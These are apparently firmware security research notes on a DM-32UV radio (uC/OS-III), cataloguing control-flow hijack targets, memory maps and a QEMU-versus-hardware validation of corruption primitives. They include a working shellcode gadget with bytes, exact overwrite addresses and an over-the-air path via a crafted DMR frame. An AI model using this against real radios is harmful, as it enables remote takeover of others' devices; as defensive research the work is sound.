- **WHERE:** any armed `OS_TMR`'s +0x8 (SURVEY candidate `0x3e140`). **WHAT:** a clean `fn(arg)` the Timer Task
  calls when the timer expires. **WHY:** a direct, well-formed indirect call with a controlled argument —
  Mechanism B. **CAVEAT:** the live timer wheel looked **empty** (no armed OS_TMR with a code callback;
  `OS_CFG_TMR_EN` may be 0 on the testbed). Re-scan during DMR RX/TX or menu activity, when a feature may arm
  one. High value *if* a timer is live.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t13--sram-dispatch-table--0x18000804-147-code-ptrs---surv----biggest-surface"></a>
##### T13 — SRAM dispatch table @ `0x18000804` (~147 code-ptrs)   ○SURV   ★ biggest surface
- **WHERE:** `0x18000804` in writable SRAM (SURVEY; SRAM is more build-stable but verify). **WHAT:** 147
  contiguous code pointers (`0x0301xxxx`) indexed by an indirect call. **WHY:** the **largest and easiest** WWW
  landing — one contiguous writable array; overwrite entry *k* and the next indexed call through *k* jumps to
  you. Mechanism B. No task corruption. The prime target for a firmware-bug WWW (contiguous, no alignment
  puzzles, many entries so some are hit frequently).
- **HOW:**
```
   call site:  idx = <computed> ; fn = table[idx] ; jsr fn
   0x18000804 + 4*k  ──write──► &your_code      ==>  the next call with idx==k -> your_code
```

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t14--iram-dispatch-table--0x39058-10-code-ptrs---surv"></a>
##### T14 — IRAM dispatch table @ `0x39058` (~10 code-ptrs)   ○SURV
- Same mechanism as T13 but in IRAM, fewer entries. `0x39xxx` is in the shifted region → re-scan on c5e2572a.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t15--sram-fsop-vtables--0x18000834--0x18000a84--0x18000ab8--0x18000b10--0x18000b38---surv"></a>
##### T15 — SRAM FSOP vtables @ `0x18000834 / 0x18000a84 / 0x18000ab8 / 0x18000b10 / 0x18000b38`   ○SURV
- **WHAT:** C++-style method vtables in modem AHB SRAM (8 / 1-3 / 7-18 / 8 / 8 method ptrs; counts vary by
  survey). **WHY:** classic FSOP — overwrite a method pointer, the next method call through that object vectors
  to you. Mechanism B. Many indirect sites feed these (SURVEY: 58 indirect sites, 20 singletons). Writable SRAM.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t16--defcb-callback-slots--0x3e16c--0x3e174--drain-0x03032aa0---surv"></a>
##### T16 — defcb callback slots @ `0x3e16c` / `0x3e174` + drain `0x03032aa0`   ○SURV
- **WHAT:** two RAM slots `{fn@+0x0, arg@+0x4}`; the drain at `0x03032aa0` does `fn=*slot; arg=*(slot+4); jsr
  fn; *slot=0` (**call-then-clear**). **WHY:** write `fn→0x3e174, arg→0x3e178` and the drain calls `fn(arg)`
  once. Mechanism B, self-clearing (one-shot, tidy). `0x3exxx` is shifted → re-locate on c5e2572a; also confirm
  the drain's *caller* (task vs inline).
```
   0x3e174 (fn)  ──write──► &your_code
   0x3e178 (arg) ──write──► your_arg
        drain @0x03032aa0:  fn=*slot ; arg=*(slot+4) ; jsr fn ; *slot=0   ==> your_code(your_arg), once
```

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--3-contiguous-target-map-where-every-object-lives"></a>
#### 3. Contiguous target map (where every object lives)

```
 ADDR (LIVE c5e2572a)   OBJECT                                   MECH  TRIGGER         status  note
 =============================================================================================================
 IRAM  0x00010000  ┌ VECTOR TABLE (VBR), 32xu32                   C    next exc/IRQ #n  ✅HW   T5  vec16=0x10040
                   │   vec0=0x0300c000 vec7=0x0300c08c (free)
                   │   vec1-6,8-31=0x030e1160 (dbg2-owned)
       0x00010878  │ idle loop  / 0x00010988 restore trampoline   -    -               -     (restore pipeline)
       0x0002f02c  ┤ end .text copy
       0x0003eaa0  │ TCB InputAlter (prio 37)                      A    task switch     ✅HW   T4
       0x000423ec  │ OS_AppTimeTickHookPtr = 0x030e112e            B    every ~1ms      ✅HW   T6  ★recurring
       0x000423xx  │ NULL app hooks (TaskSw/Idle/Stat/...)         B    hook cadence    ○SURV  T7
       0x00042238  │ OSTCBCurPtr                                   A    ctx save        ⚠DIV   T8  valid StkPtr=1:1
       0x00042250  │ TCB Tick(59) 0x42324 Timer(58) 0x42918 Stat   A    task switch     ✅HW   T4
       0x0004277c  │ TCB ISR-Queue (prio 0)  0x4284c TCB Idle(63)  A    task switch     ✅HW   T4
       0x000429e4  │ OSTCBHighRdyPtr                               A    ctx restore     ◐HW   T9  self-healing
       0x0004xxxx  │ OSRdyList[] / OSPrioTbl (recompute inputs)    A    ctx restore     ○SURV  T10 ★durable
       0x00050000  │ dbg2 PRIVATE exec region (RWX)                -    stage here      ✅HW   payload/fake-frame
       0x00056540  │ free gap 0x56540..0x56600 (NOT canary'd,RWX)  -    stage here      ✅HW   gadget/fake-frame
       0x00058000  └ end IRAM
 -------------------------------------------------------------------------------------------------------------
 TASK   StkPtr+0x34 = r13 (0x0306c12c)  <-- NOT PC (the trap)     A    -               ✅HW   T3
 STACK  StkPtr+0x40 = stage-1 PC (0x00010988)                      A    task switch     ✅HW   T2
 FRAME  StkPtr+0x48 = stage-2 rte EPC (app 0x03067ea6)             A    task switch     ✅HW   T1  ★best 1-word
 -------------------------------------------------------------------------------------------------------------
 SRAM2 0x18000000  ┌ ISR scratch (0x18000bcc = saved ISR SP)       -    -               -
       0x18000804  │ dispatch table ~147 code-ptrs                 B    indexed call    ○SURV  T13 ★biggest
       0x18000834  │ FSOP vtables (0x834/0xa84/0xab8/0xb10/0xb38)  B    method call     ○SURV  T15
       0x18007b00  │ test/payload scratch sink                     -    -               -
       0x18008000  └ end SRAM2
 -------------------------------------------------------------------------------------------------------------
 SURVEY (re-scan on c5e2572a before use — region shifted 0x3fxxx->0x42xxx):
       0x00039058  dispatch table ~10 code-ptrs (IRAM)            B    indexed call    ○SURV  T14
       0x0003e16c  defcb slots {fn,arg} + drain 0x03032aa0        B    drain call      ○SURV  T16
       0x0003e140  OS_TMR.CallbackPtr candidate                   B    timer expire    ○SURV  T12
 -------------------------------------------------------------------------------------------------------------
 FLASH 0x0300c000  XIP code+const (RO to CPU): OSTimeGet 0x0306c12c, app resume 0x03067ea6  -> CALL targets only
 =============================================================================================================
```

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--4-why-each-class-is-a-good-candidate--the-selection-logic"></a>
#### 4. Why each class is a good candidate — the selection logic

```
            DURABLE?        TRIGGER           CONTEXT        REVERSIBLE?   BLAST     VALID   -> when to pick
 T1 +0x48   1-shot/self-heal next task sched   task (full)   YES (clean)   tiny      ✅HW    default; stealth demo
 T4 TCB.Stk 1-shot          next task sched     task (full)   via restore   small     ✅HW    need full REGISTER control
 T5 vector  persists        next exc/IRQ #n     exception     save/restore  medium    ✅HW    earliest/most-privileged
 T6 tickhk  PERSISTS        every ~1ms          tick-ISR      save/restore  medium    ✅HW    "fires on its own", fast
 T7 hooks   PERSISTS        hook cadence        kernel        save/restore  medium    ○SURV   independent recurring slot
 T10 rdylist PERSISTS       every schedule      task          hard          large     ○SURV   durable scheduler hijack
 T11 pend   event-gated     on post/signal      task          medium        medium    ○SURV   stealth, event-triggered
 T13 table  PERSISTS        indexed call        caller        save/restore  small     ○SURV   biggest WWW surface
 T16 defcb  1-shot(clears)  drain               caller        auto-clears   tiny      ○SURV   tidy one-shot fn(arg)
 T8 CurPtr  self-reverts    next sched          task          yes           small*    ⚠DIV    *clean w/ VALID fake StkPtr;
                                                                                              sentinel StkPtr = HW-only fault
 T9 HighRdy 1-window        next sched          task          yes           small     ◐HW     only if you win the race
```

Reading the table: **reversibility + tiny blast + HW-validated** makes **T1** the everyday choice; reach for
**T4** when you need the whole register file, **T6/T7** when you need it to fire repeatedly on its own,
**T13/T15** when a firmware WWW bug (not the debuglink) is the write primitive and a contiguous SRAM array is the
easiest thing to hit, and **T10** when you need a scheduler hijack that survives the next `OSSched`.

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--5-how-a-write-actually-lands-on-these--reachability-from-a-real-bug-not-just-the-debuglink"></a>
#### 5. How a write actually lands on these — reachability (from a real bug, not just the debuglink)

The debuglink (`poke`/`writew`) can write every target directly — that's how they were validated. But the point
of the catalog is which targets a *firmware bug* can reach without a debuglink:

```
  bug#1  addAprsRecord stack overflow (saved r15)   ──► DIRECT PC control (overwrite the return address)
         (equivalent to T1/T2 but on the overflowing function's own frame)

  bug#2  DMR reassembler write-what-where @0x3bfd4  ──► write a CHOSEN WORD to a CHOSEN ADDRESS
         |                                               |-> T13 dispatch-table entry 0x18000804+4k  (easiest)
         |                                               |-> T6  tick hook 0x423ec                   (recurring)
         |                                               |-> T16 defcb fn/arg 0x3e174                (one-shot)
         |                                               |-> T4  a TCB.StkPtr -> fake frame          (full regs)
         |                                               |-> T15 an FSOP vtable method ptr
         v
  debuglink peek/poke  ──► all of the above, instrumented (stage + watch it fire) — the research oracle
```

**OTA path:** bug#2 is RF-reachable (a crafted DMR data frame drives the reassembler WWW) — see the bench/RF
notes. That is what turns "a word to an address" into an over-the-air control-flow redirect: pick a target above
whose trigger fires on its own (T6) or on an action the attacker can cause (T11 post, T13 indexed call).

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--6-the-honest-validation-method-so-a-new-target-isnt-mis-identified"></a>
#### 6. The honest validation method (so a new target isn't mis-identified)

Do **not** guess which slot is the PC from its static value (both `0x0306c12c`@+0x34 and `0x03067ea6`@+0x48 look
like return addresses). For any candidate flow-control word:

```
   1. write an EVEN, UNMAPPED sentinel (0xDEADBEE0) into the candidate slot
   2. resume / trigger the mechanism
   3. read dbg2's captured fault record:
         EPC == 0xDEADBEE0   -> that slot IS the PC          (T1/T2 confirmed this way)
         fault elsewhere     -> that slot feeds a deref, not PC directly (e.g. r4/r6, PSR images)
         no clean fault      -> it's a plain register (e.g. +0x34 = r13)  [T3]
   HARNESS RULE: when a test both HALTS and expects a FAULT, filter the record by kind==CPU_fault AND wait for
   halt_mode==3. A loose "fault_seq bumped" check grabs your OWN manual-halt record (idle-loop EPC 0x10878) and
   fabricates a false QEMU-vs-HW discrepancy. (This exact bug once mis-flagged +0x40; see primitives §4.)
```

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--7-safety-recap-applies-to-every-target-here"></a>
#### 7. Safety recap (applies to every target here)
- Any CPU fault → dbg2 captures the record then **freezes the whole radio** (`halt_mode=3`); recover with dbg2
  `reset` (warm reboot ~0.36 s, state persists). Run fault-prone target tests only on a **benign task**
  (Led Manage / ScanDisp), deliberately, never unattended. **T8 (CurPtr) faults the radio only if the fake
  TCB's StkPtr is invalid** (a valid cloned StkPtr is 1:1 clean) — still keep RESET ready for any CurPtr work.
- Flash only via `python3 -m rfoundry flash ... --route bootloader --no-reporting --yes`; never flash the
  QEMU-only patches (ALPU `0x0c741e`, hwbind `0xb10c`), bootloader `0x03000000..0x0300BFFF`, or sector `0xb000`.
- Confirm port↔radio by `ping` (→ `UCOS-DBG1`) before every op; the mapping drifts. Owner identity is private;
  always `--no-reporting`.
- Leave the radio clean: zero the gadget gap (`0x56540`), restore any saved vector/hook/StkPtr, let benign tasks
  self-heal (+0x48 → `0x03067ea6`), verify `canary_ok` + `running`.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--8-cross-references"></a>
#### 8. Cross-references
- `memory_corruption_primitives.md` — the primitive-centric view, the full 1:1 QEMU/HW matrix, the two-stage
  frame derivation, "what previous attempts got wrong", and the contiguous memory map.
- `rtos_flow_redirection_targets.md` — the per-RTOS-object detail (TCB table, scheduler globals, hooks).
- `../../../Downloads/Firmware/writeups/DM32_032_LIVE_TARGET_MAP.md` — the live peek survey (dispatch tables,
  FSOP vtables, candidate handler ptrs) that the SURVEY addresses come from.
- `../../../Downloads/Firmware/writeups/EXPLOIT_PRIMITIVES_UCOS.md` — the bug→primitive kill-chain and the ROP
  gadget set.
- Repo: `modded_stock_debuglink/dbg2/AGENT.md` / `SKILL.md` / `CLAUDE.md`.
- Scripts (scratchpad): `validate_11.py` (1:1 harness), `p6.py` (T4), `p8.py` (T5), `p9.py`/`p9b.py`/`p9c.py` (T8/T9),
  `find_highrdy.py` (located T9), `scan_all.py`/`find_pc_offset.py` (T1/T2/T3 map), `g_redir.bin` (T1 gadget).


---

<a id="doc-firmware-writeups-memory-corruption-primitives-md"></a>
## Firmware/writeups/memory_corruption_primitives.md

<a id="doc-firmware-writeups-memory-corruption-primitives-md--memory-corruption--flow-redirection-primitives-vs-the-dm-32uv-032--assessment--hw-validation"></a>
### Memory-corruption & flow-redirection primitives vs the DM-32UV (.032) — assessment + HW validation

Authorized research on the owner's own radio (Radio A). Updated 2026-12-03 with **1:1 hardware validation**:
every primitive proven in QEMU was re-run on the physical radio and compared. RTOS and target are settled
below. All hardware work used the dbg2 debuglink (build **c5e2572a**, live on Radio A @ /dev/cu.usbserial-83420)
and `python3 -m rfoundry flash` for any flashing. QEMU = `qemu-system-cskyv2 -M dm32 -cpu ck803` booting the
*exact same* build (`out/DM32_032_dbg2_c5e2572a_full.bin`) + only two never-flashed emulator patches.

<a id="doc-firmware-writeups-memory-corruption-primitives-md--0-two-questions-answered-first"></a>
#### 0. Two questions answered first

**"Is calling shellcode staged in RAM blocked — by the RTOS, on purpose?"**  No. It was never the RTOS or the
CPU. There is **no MPU/NX** in this configuration: IRAM is read-write-execute and the CPU runs supervisor with
IE+EE set. The only thing that ever returned `BAD_ARGS` for a RAM target was **dbg2's own CALL
address-validation gate** — a safety check in *our* firmware. `is_code()` (src/dbg2.c:226) whitelists only the
kernel `.text` copy `0x10000..0x2f02c` and XIP flash `0x0300c000..0x030e8000`; the staging region
`0x50000..0x58000` is not "code", so the first `cmd_call` version `if (!is_code(target)) -> BAD_ARGS` rejected
it. We widened the gate (src/dbg2.c:906) to also accept any even IRAM address `0x10000..0x58000`. So:
  * "...staged RAM shellcode is blocked"  = the **pre-fix dbg2 gate** (our own check).
  * "CALL works on the real radio: staged shellcode returns correct results, incl. overflow" = **post-fix**,
    and is now confirmed **1:1 on hardware** (see the matrix). Not a contradiction — two states of our code.

**"µC/OS-II QEMU? not the FreeRTOS one?"**  The radio runs **µC/OS-III** (not II, not FreeRTOS). Firmware
strings are explicit: `uC/OS-III Idle Task / Tick Task / Stat Task / Timer Task / ISR Queue Task`. There is no
FreeRTOS firmware anywhere in the QEMU tree (grep: zero hits). There is only one emulation target and it boots
the **actual flashed firmware image** — the RTOS under test *is* the radio's RTOS, by construction (same build
c5e2572a). The RE team's own doc (`dm32uv-qemu-work/dm32uv-re/docs/rtos-and-memory.md`) agrees: "The DM-32 runs
uC/OS-III".

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-memory-corruption-primitives-md--1-11-qemu-vs-hardware-validation-matrix--harness-scratchpadvalidate_11py"></a>
#### 1. 1:1 QEMU vs HARDWARE validation matrix  (harness: scratchpad/validate_11.py)

| # | primitive | QEMU | HARDWARE (Radio A) | match |
|---|-----------|------|--------------------|:-----:|
| P1 | arbitrary RAM/flash read | tickhook 0x030e112e, flashword 0xe27d14d1, vec0 0x0300c000 | identical | ✅ |
| P2 | arbitrary RAM write (IRAM gap + SRAM2) | round-trips 0x5A5AA5A5 | identical | ✅ |
| P3 | XIP flash write | no-op, value unchanged, no freeze | no-op, value unchanged, no freeze | ✅ |
| P4a | CALL **staged RAM shellcode** (0x56560: add,incl overflow) | 0x1337 / 0xdeadbeef | 0x1337 / 0xdeadbeef | ✅ |
| P4b | CALL stock fn (OSTimeGet) | returns live tick | returns live tick | ✅ |
| P5a | corrupt **+0x48** -> PC (sentinel 0xDEADBEE0) | EPC==0xdeadbee0, CPU fault | EPC==0xdeadbee0, CPU fault | ✅ |
| P5b | corrupt **+0x40** -> PC (sentinel) | EPC==0xdeadbee0, CPU fault | EPC==0xdeadbee0, CPU fault | ✅ |
| P5c | corrupt **+0x34** (= r13) | NOT PC (no clean fault) | NOT PC (no clean fault) | ✅ |
| P5d | **reversible redirect @ +0x48** (marker + chain-back) | marker fires, 0 CPU faults, self-heals | marker fires, 0 CPU faults, self-heals | ✅ |
| P7 | hook ptr is live code (0x423ec) | 0x030e112e (code) | 0x030e112e (code) | ✅ |
| P6 | **full register control** via TCB.StkPtr -> fake frame (sentinels r2..r13) | 10/10 regs = 0xC0DE000N, +0x48 gadget ran | 10/10 regs = 0xC0DE000N, +0x48 gadget ran | ✅ |
| P8 | **vector redirect**: write VBR[16] (0x10040), fire `trap 0` | handler ran, marker 0xBEEF0001 @0x18007b20, EPC-advance ok | identical | ✅ |
| P9a | **OSTCBHighRdyPtr @0x429e4** -> fake TCB clone | OSSched **recomputes** HighRdy -> idle 0x4284c (revert) | identical: recomputed -> idle 0x4284c | ✅ |
| P9b | **OSTCBCurPtr @0x42238**, fake TCB with **INVALID (sentinel) StkPtr** | clean: reverts, healthy (never derefs the bad StkPtr) | **CPU FAULT** vec6/trace @OSTimeGet in ISR-Queue task | ⚠️ **DIVERGES** |
| P9c | **OSTCBCurPtr @0x42238**, fake TCB with **VALID (cloned) StkPtr** | clean: CurPtr reverts to idle 0x4284c, healthy | **clean: CurPtr reverts to idle 0x4284c, healthy** | ✅ |
| R | fault -> freeze -> RESET recovery | (QEMU restartable) | warm reboot ~0.36 s, state persists | ✅ |

**Discrepancies: ONE, now precisely characterized (P9b vs P9c).** Every PC/register/vector primitive (P1-P8,
P9a) is byte-for-byte identical QEMU vs hardware. The genuine divergence is narrow and was pinned down by a
controlled A/B (chased 2026-12-03):
  * **P9c — `OSTCBCurPtr` → fake TCB with a VALID (cloned) StkPtr: 1:1 CLEAN on QEMU *and* hardware.** Resume
    "ok", no fault, CurPtr reverts to idle `0x4284c` on its own, radio healthy. So **corrupting `OSTCBCurPtr`
    is NOT fatal per se.**
  * **P9b — `OSTCBCurPtr` → fake TCB with an INVALID (sentinel) StkPtr: QEMU tolerates it, HARDWARE faults**
    (CPU fault vector 6 / *trace*, EPC `0x0306c12c` = OSTimeGet, in the prio-0 `uC/OS-III ISR Queue Task`),
    freezing the radio (recovered by RESET).
  **Exact root cause (confirmed by the A/B): hardware dereferences `OSTCBCurPtr->StkPtr` during the halt/resume
  window; QEMU does not before the scheduler heals CurPtr.** On silicon the debuglink halt lands in the prio-0
  ISR Queue Task and the resume path touches `*CurPtr->StkPtr`, so an *invalid* StkPtr faults; in QEMU the halt
  lands in the idle task and that deref never happens before CurPtr is reverted. A *valid* StkPtr satisfies the
  HW deref, so both platforms agree (P9c). **Takeaway for the harness: QEMU is faithful for every exploitation
  primitive; for scheduler-pointer corruption, build the fake TCB with a VALID StkPtr (and confirm on hardware)
  — a sentinel StkPtr is an HW-only landmine the emulator will not reproduce.** (P9a, the HighRdy-recompute
  path, is also 1:1.) One earlier *apparent* discrepancy (+0x40 "faulted at 0x10878" in an early QEMU scan) was
  a **harness bug**, not silicon — see §4. Live-state deltas (OSTCBCurPtr/OSTickCtr values) are expected and
  are not discrepancies.

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-memory-corruption-primitives-md--2-the-corrected-finding-the-µcos-iii-task-context-frame-has-a-two-stage-restore"></a>
#### 2. The corrected finding: the µC/OS-III task context frame has a TWO-STAGE restore

A blocked task's saved frame (offsets from `StkPtr` = `TCB+0x00`), verified by a register-dump gadget run AS
the resumed task, and by the sentinel-EPC method on BOTH QEMU and hardware:

```
  StkPtr -> +0x00  0x18000bcc   (saved working word / ISR-SP image)
            +0x04  ........
            +0x08  r2           \
            +0x0c  r3            |
            +0x10  r4  (=PSRimg) |
            +0x14  r5            |  saved GP registers r2..r13
            +0x18  r6            |  (contiguous block, +0x08..+0x34)
            +0x1c  r7            |
            +0x20  r8            |
            +0x24  r9            |
            +0x28  r10           |
            +0x2c  r11           |
            +0x30  r12           |
            +0x34  r13  0x0306c12c   <-- NOT the PC. (the original mistake lived here)
            +0x38  0x00010988   (saved working word)
            +0x3c  0x80000140   (PSR/EPSR image)
  STAGE 1:  +0x40  0x00010988   <== PC-CONTROL SLOT #1  (OSCtxSw stage-1 resume address)
            +0x44  0x80000140   (EPSR for the stage-2 rte)
  STAGE 2:  +0x48  0x03067ea6   <== PC-CONTROL SLOT #2  (stage-2 `rte` EPC = where the task really resumes)
            +0x4c  0x00000000   (SP sits here after the frame is popped: StkPtr+0x4c)
```

How a written word becomes the program counter (the restore pipeline):

```
   OSSched/OSCtxSw restore
          |
          |  ldm r2-r13,(sp)        ; load +0x08..+0x34 into r2..r13   (corrupting these = garbage regs, not PC)
          v
   load stage-1 resume PC  <--------- +0x40   ======================================\
          |  (ld r15,(sp,0x40); rts / branch)                                        |  write here
          v                                                                          |  -> PC = your value
   trampoline @ 0x00010988  -------- uses EPSR @ +0x44, EPC @ +0x48 -----\           |
          |  rte                                                          |          |
          v                                                              v           v
   TASK RESUMES at  <--------------- +0x48 (0x03067ea6 for app tasks) ===[ PC ]===  (fetch)
```

So **two words reach the PC** — +0x40 (stage-1) and +0x48 (stage-2 `rte` EPC). Corrupting either lands your
value in PC (proven by EPC==sentinel on QEMU *and* hardware). Corrupting the PSR/EPSR images (+0x3c/+0x44) or
the pointer-like regs (+0x10/+0x18) makes the restore fault *elsewhere* (in the trampoline), not at your value.
Corrupting the plain register slots (+0x08/+0x14/+0x20/+0x30/+0x34=r13/+0x38/+0x44/+0x4c) injects a garbage
register and the task runs on (a *delayed* crash if that register is later used as a pointer — which is exactly
what sank the first attempt).

For app tasks (keys, menu, Led Manage, rx/tx, ...) +0x48 == `0x03067ea6` universally (same OSSched return
site). Kernel tasks have their own values at +0x48 (Tick `0x00012832`, Stat `0x00013d58`) — the slot is the
same, the value is task-specific.

<a id="doc-firmware-writeups-memory-corruption-primitives-md--best-primitive-reversible-redirect--0x48--proven-on-hardware-non-destructive"></a>
##### Best primitive: reversible redirect @ +0x48  (proven on hardware, non-destructive)
Overwrite `StkPtr+0x48` with a staged gadget address. When the task next resumes, your gadget runs with
`r15 = your value`, `r0..r14 =` the task's real registers, SP already popped (`StkPtr+0x4c`), PSR already
`0x80000140`. Do your work, then chain back exactly as stock would — reload `r15 = 0x03067ea6; rts`. The task
continues and, next time it blocks, rebuilds a clean frame (self-healing). Gadget (38 B), QEMU+HW proven:

```asm
    subi  r14,r14,4              ; borrow one scratch GPR on the task's own stack
    st.w  r0,(r14,0)
    movih r15,0x1800 ; ori r15,r15,0x7b00   ; r15 = your scratch sink (payload target)
    movih r0,0xD00D  ; ori r0,r0,0xF00D     ; marker value (replace with your payload)
    st.w  r0,(r15,0)
    ld.w  r0,(r14,0) ; addi r14,r14,4       ; restore scratch + SP
    movih r15,0x0306 ; ori r15,r15,0x7ea6   ; r15 = original resume PC 0x03067ea6 (app tasks)
    rts                                       ; == jmp r15 : byte-identical to the stock resume
```
bytes: `21 14 00 b8 2f ea 00 18 ef ed 00 7b 20 ea 0d d0 00 ec 0d f0 0f dc 00 20 00 98 01 14 2f ea 06 03 ef ed a6 7e 3c 78`

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-memory-corruption-primitives-md--3-primitive-catalog-status-hw--proven-on-the-radio-qemu--emulation"></a>
#### 3. Primitive catalog (status: HW = proven on the radio; QEMU = emulation)

- **P1 arbitrary read (HW).** `peek`/`readw`; fault-tolerant (per-word fault vec; unmapped read raises, link lives).
- **P2 arbitrary RAM write (HW).** `poke`/`writew` to IRAM 0x10000..0x58000 (incl. the 0x50000..0x58000 exec
  region and the non-canary-checked free gap 0x56540..0x56600) and SRAM2 0x18000000..0x18008000.
- **P3 flash is read-only to the CPU (HW).** XIP store is a silent no-op (probe-guarded, no freeze). Persistence
  needs the SPI-NOR controller / rfoundry, not a memory-corruption chain.
- **P4 arbitrary code execution: CALL (HW).** `CMD_CALL` 0x17: set r0..r3, run on the fault stack, `jsr target`,
  return r0. Stage shellcode in free IRAM and call it, or call stock functions. The headline RCE primitive.
- **P5 task-frame PC hijack (HW).** Overwrite +0x40 or +0x48 of a blocked task -> PC in task context. +0x48 is
  the clean, reversible slot (§2).
- **P6 full register control via TCB.StkPtr -> fake frame (HW, 1:1).** Repoint `TCB.StkPtr` at a fake frame
  (free gap 0x56540) that is a clone of the real frame with r2..r13 overwritten by sentinels `0xC0DE000N` and
  +0x48 pointing at a register-dump gadget. **Caveat: r4(+0x10) and r6(+0x18) must stay cloned** — the restore
  trampoline dereferences them, so sentinels there fault instead of giving control. With those two cloned,
  **10/10** of the remaining GPRs are attacker-chosen AND PC is the gadget — proven identical QEMU and hardware.
- **P7 function-pointer hijack (HW: ptr is live).** `OS_AppTimeTickHookPtr @0x423ec` (0x030e112e) is called every
  tick; NULL app hooks (TaskSw/Idle/Stat) become call targets if written.
- **P8 vector table @ VBR 0x10000 (HW, 1:1).** 32×u32 vector table in writable IRAM. Write a staged trap handler
  into the free gap, point `VBR[16]` (`0x10040`) at it, fire `trap 0` via CALL -> handler runs in exception
  context (marker 0xBEEF0001 landed @0x18007b20), restore the vector after. **Key C-SKY gotcha: `trap` sets EPC
  to the trap instruction itself, so a plain `rte` re-executes the trap forever (infinite loop / dead link). The
  handler must advance EPC (`mfcr r2,epc; addi r2,4; mtcr r2,epc`) before `rte`.** With that fix, 1:1 QEMU/HW.
- **P9 scheduler pointers (HW, mixed).** `OSTCBCurPtr @0x42238` (ctx-save target) and **`OSTCBHighRdyPtr
  @0x429e4`** (ctx-restore target; located by scanning IRAM .text for the literal 0x42238 — 0x429e4 is its
  paired literal in the OSCtxSw/OSSched pools). Both track the current/next task (= idle 0x4284c when quiescent).
  - **P9a HighRdy redirect — 1:1, but self-healing.** Point `OSTCBHighRdyPtr` at a fake TCB clone; the very next
    `OSSched` **recomputes** HighRdy from the ready list and overwrites your value (reverts to idle 0x4284c) on
    both QEMU and hardware. So HighRdy is not a durable single-write redirect — it is recomputed every schedule.
  - **P9b/P9c CurPtr corruption — the divergence, A/B-pinned (see §1).** `OSTCBCurPtr @0x42238` is the ctx-save
    target. **Not fatal per se:** pointing it at a fake TCB with a **VALID (cloned) StkPtr is 1:1 clean on QEMU
    AND hardware** (P9c — CurPtr reverts to idle, healthy). Pointing it at a fake TCB with an **INVALID (sentinel)
    StkPtr faults on hardware but not QEMU** (P9b). Root cause: hardware dereferences `*CurPtr->StkPtr` in the
    halt/resume window (halt lands in the prio-0 ISR Queue Task), QEMU does not (halt lands in idle). **Rule:
    build fake TCBs with a VALID StkPtr; a sentinel StkPtr is an HW-only landmine QEMU won't show.**
- **P10 watch-engine corruption window (HW).** FREEZE-watch a target word to win a TOCTOU race and mutate under halt.

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-memory-corruption-primitives-md--4-what-the-previous-attempts-got-wrong-and-how-it-was-recreatedresolved"></a>
#### 4. What the previous attempts got wrong, and how it was recreated/resolved

**Mistake 1 — wrong offset (+0x34).** The first flow-redirection note called `StkPtr+0x34` (value `0x0306c12c`)
the "saved resume PC" and the first PoC wrote the gadget address there. `0x0306c12c` *looks* like a kernel
return address, so a static read of the frame guessed it. **It is actually saved r13.** Writing the gadget
address into r13 does not change PC; the task resumes, later uses r13 as a pointer, and crashes/hangs with no
clean fault — which presented as "marker never fired AND the radio stopped responding" (a wedge, not a
redirect). The frame holds *two* flash-code-looking words (`0x0306c12c` @ +0x34 and `0x03067ea6` @ +0x48); the
static guess picked the wrong one.

**How it was recreated and pinned (the method):** instead of guessing, write an **even, unmapped sentinel
(0xDEADBEE0)** into each candidate slot, resume the task, and read dbg2's captured **fault EPC**. If
`EPC == sentinel`, that slot was loaded into PC. This is unambiguous and needs no disassembly. Result: +0x40 and
+0x48 (and only those) are PC. +0x34 produces no clean PC fault (it is r13). Verified on QEMU and on hardware.

**Mistake 2 — a harness bug that almost became a false QEMU-vs-HW discrepancy.** An early QEMU scan reported
`+0x40 -> fault @0x00010878` (looked like "+0x40 is not PC in QEMU"). But `0x00010878` is the idle-loop address,
and the *manual halt* we issue to write the frame creates its own record. The loose wait condition
(`fault_seq increased`) grabbed **our own halt record** before the real CPU fault fired, so it read the
idle-loop EPC, not the sentinel. When the same +0x40 case was run on hardware with a fixed harness (wait for
`halt_mode==3` AND record `kind==CPU_fault`), it gave `EPC==sentinel`. Re-running the *fixed* harness on QEMU
then also gave `EPC==sentinel`. **So QEMU and hardware agree; the "discrepancy" was ours.** Lesson baked into
validate_11.py: when a test both halts and expects a fault, filter the fault record by kind and wait for the
fault freeze, never just a sequence bump.

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-memory-corruption-primitives-md--5-contiguous-memory-map--every-usable-flow-control-corruption-object"></a>
#### 5. Contiguous memory map — every usable flow-control-corruption object

Writable unless marked RO. "FLOW" = corrupting it can change control flow. Addresses live on Radio A / QEMU.

```
 ADDR            REGION / OBJECT                              W?   FLOW  how corruption redirects execution
 ============================================================================================================
 0x00010000  ┌ IRAM: VECTOR TABLE (VBR), 32 x u32            RW   FLOW  overwrite a handler -> next exc/IRQ of
             │   vec0=0x0300c000(reset) vec7=0x0300c08c                 that number jumps to your code (ISR ctx)
             │   vec1-6,8-31=0x030e1160 (dbg2 fault entry)
 0x00010080  ├ IRAM: KERNEL .text copy (OSSched/OSCtxSw/      RW*  (FLOW via its data, not the bytes: CPU can
             │   OSIntExit/CPU_SR_*, the restore trampoline          write here, so in principle patch an insn,
             │   @~0x10988/0x10878)                                  but normal path is the frames below)
 0x0002f02c  ┤ end of .text copy
 0x0002f02c  │ IRAM/SRAM: kernel BSS + OS objects
 0x00034000  │   ── OS_TCBs (per task) ───────────────────── RW   FLOW  TCB+0x00 StkPtr: repoint to a fake frame
